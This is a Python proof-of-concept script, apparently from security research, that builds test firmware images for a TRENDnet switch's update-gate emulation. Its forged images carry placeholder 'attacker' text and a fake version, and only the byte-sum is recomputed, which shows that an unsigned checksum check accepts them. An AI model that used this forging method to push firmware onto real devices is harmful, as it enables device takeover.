#!/usr/bin/env python3
"""Build the test images for the B16-27 update-gate emulation.

Usage: make_images.py <vendor.zip> <outdir>

  T1_vendor_v2.hex        official TRENDNET-2-10-024-FW.hex, untouched (control)
  T2_forged_v2.hex        official v2 image whose squashfs payload carries attacker
                          bytes and a different version trailer; byte-sum recomputed
  T2b_forged_min.hex      forged from scratch: 4 KiB "squashfs" chunk of attacker text
  T3_badsum.hex           T2b with one payload byte flipped AFTER the sum (control)
  T4_type1.hex            T2b with type byte 0x2B = 1 (control)
  T5_product.hex          T2b with product "NOVENDOR-XX" (control)
  T6_board8.hex           T2b with board mask 8 (control)
  T7_vendor_v1.hex        official TEG-524WS-1-10-026-ALL.hex (older release)
  T8_vendor_v3.hex        official TRENDNET-3-01-012-FW.hex (AES Crypt chunks)
"""
import os
import sys
import zipfile

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from unpack_check import build_chunk, parse_chunks  # noqa: E402


def main():
    zpath, outdir = sys.argv[1], sys.argv[2]
    os.makedirs(outdir, exist_ok=True)
    zf = zipfile.ZipFile(zpath)
    v2 = zf.read("TRENDNET-2-10-024-FW.hex")
    v1 = zf.read("TEG-524WS-1-10-026-ALL.hex")
    v3 = zf.read("TRENDNET-3-01-012-FW.hex")

    def write(name, blob, note):
        with open(os.path.join(outdir, name), "wb") as f:
            f.write(blob)
        print("%-22s %10d bytes  %s" % (name, len(blob), note))

    write("T1_vendor_v2.hex", v2, "official 2.10.024, untouched")
    write("T7_vendor_v1.hex", v1, "official 1.10.026, untouched")
    write("T8_vendor_v3.hex", v3, "official 3.01.012, untouched (AES Crypt)")

    # ---- T2: official v2, attacker bytes inside the squashfs payload ----------
    chunks, _ = parse_chunks(v2)
    out = b""
    for c in chunks:
        p = bytearray(c["payload"])
        if c["name"] == "squashfs":
            # 1 KiB of attacker data in the middle of the rootfs image and a
            # new version trailer; nothing an integrity check should accept
            p[len(p) // 2:len(p) // 2 + 1024] = (b"ATTACKER PAYLOAD / B16-27 PoC   ").ljust(32, b"!") * 32
            p[-0x20:-0x20 + 8] = b"9.99.999"
        else:
            p[-0x20:-0x20 + 8] = b"9.99.999"
        out += build_chunk(c["product"], c["name"], c["section"], c["enc"], c["typ"],
                           c["board"], c["loadaddr"], bytes(p), fix_checksum=True)
    write("T2_forged_v2.hex", out, "v2 + 1 KiB attacker data in squashfs + version 9.99.999, byte-sum recomputed")

    # ---- forged from scratch ------------------------------------------------
    text = (b"ATTACKER CONTROLLED FIRMWARE PAYLOAD - B16-27 PoC - "
            b"no signature, no vendor tooling, only the byte-sum was recomputed. ")
    payload = bytearray((text * 64)[:0x1000 - 0x20])
    payload += b"9.99.999".ljust(0x10, b"\0") + b"CAMEOTAG" + b"\0\0\0\1" + b"\xca\xfe\xba\xbe"
    assert len(payload) == 0x1000
    common = dict(product="TRENDNET", name="squashfs", section=4, enc=0, typ=2,
                  board=4, loadaddr=b"\0" * 12)
    min_img = build_chunk(payload=payload, fix_checksum=True, **common)
    write("T2b_forged_min.hex", min_img, "forged from scratch: 4 KiB 'squashfs' chunk of attacker text")
    # controls: header sum of the valid forged image, payload/header then altered
    stale = parse_chunks(min_img)[0][0]["magic"]
    bad = bytearray(min_img)
    bad[0x40 + 0x100] ^= 0xFF
    write("T3_badsum.hex", bytes(bad), "T2b with payload byte 0x100 flipped after the sum (stale checksum)")
    write("T4_type1.hex", build_chunk(payload=payload, fix_checksum=True,
                                      **dict(common, typ=1)), "T2b with type byte 0x2B = 1")
    write("T5_product.hex", build_chunk(payload=payload, fix_checksum=True,
                                        **dict(common, product="NOVENDOR-XX")),
          "T2b with product 'NOVENDOR-XX'")
    write("T6_board8.hex", build_chunk(payload=payload, fix_checksum=True,
                                       **dict(common, board=8)), "T2b with board mask 8")
    _ = stale


if __name__ == "__main__":
    main()
